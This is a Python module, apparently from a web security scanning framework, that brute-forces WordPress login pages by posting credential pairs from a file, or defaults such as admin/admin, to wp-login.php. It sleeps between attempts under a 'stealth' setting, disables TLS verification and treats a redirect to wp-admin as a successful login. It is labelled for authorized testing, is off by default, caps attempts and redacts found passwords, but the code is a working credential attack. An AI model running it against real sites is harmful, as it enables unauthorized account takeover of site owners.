"""
wp-login.php brute force with rate limiting. Authorized testing only.
"""
from __future__ import annotations

import time
from pathlib import Path
from typing import Dict, Any, List

import requests
from core.base_module import BaseModule, ModuleResult


def _load_credentials(base_path: Path, limit: int) -> List[tuple]:
    out = []
    p = base_path / "data" / "credentials.txt"
    if p.exists():
        with open(p, "r", encoding="utf-8") as f:
            for line in f:
                line = line.strip()
                if not line or line.startswith("#"):
                    continue
                parts = line.split(":", 1)
                if len(parts) >= 2:
                    out.append((parts[0].strip(), parts[1].strip()))
                if len(out) >= limit:
                    break
    if not out:
        out = [("admin", "admin"), ("admin", "password")]
    return out


class LoginBrute(BaseModule):
    module_id = "login_brute"
    name = "Login Brute"
    description = "wp-login.php brute force with rate limit (authorized only)"
    enabled_by_default = False
    config_key = "authentication"

    def run(self, target: str, context: Dict[str, Any]) -> ModuleResult:
        base = target.rstrip("/")
        if not base.startswith(("http://", "https://")):
            base = f"https://{base}"
        cfg = context.get("config", {}).get("authentication", {})
        if not cfg.get("brute_force", False):
            return ModuleResult(module_id=self.module_id, target=target, ok=True, status="skipped", data={"target": base})
        timeout = context.get("module_config", {}).get("timeout", 15)
        base_path = context.get("base_path") or Path.cwd()
        max_attempts = cfg.get("login_max_attempts", 5)
        creds = _load_credentials(base_path, limit=max_attempts)
        session = context.get("session") or requests.Session()
        if not context.get("session"):
            session.verify = False
        delay = context.get("config", {}).get("stealth", {}).get("delay_min", 1.0)

        data = {"target": base, "tested": 0, "found": None}

        try:
            for user, pwd in creds:
                data["tested"] += 1
                try:
                    r = session.post(
                        f"{base}/wp-login.php",
                        data={"log": user, "pwd": pwd, "wp-submit": "Log In"},
                        timeout=timeout,
                        allow_redirects=False,
                    )
                    if r.status_code == 302 and "wp-admin" in (r.headers.get("Location") or ""):
                        data["found"] = [user, "(redacted)"]
                        return ModuleResult(module_id=self.module_id, target=target, ok=True, status="ok", data=data)
                except Exception:
                    pass
                time.sleep(delay)
            return ModuleResult(module_id=self.module_id, target=target, ok=True, status="ok", data=data)
        except Exception as e:
            return ModuleResult(module_id=self.module_id, target=target, ok=False, status="error", error=str(e), data=data)
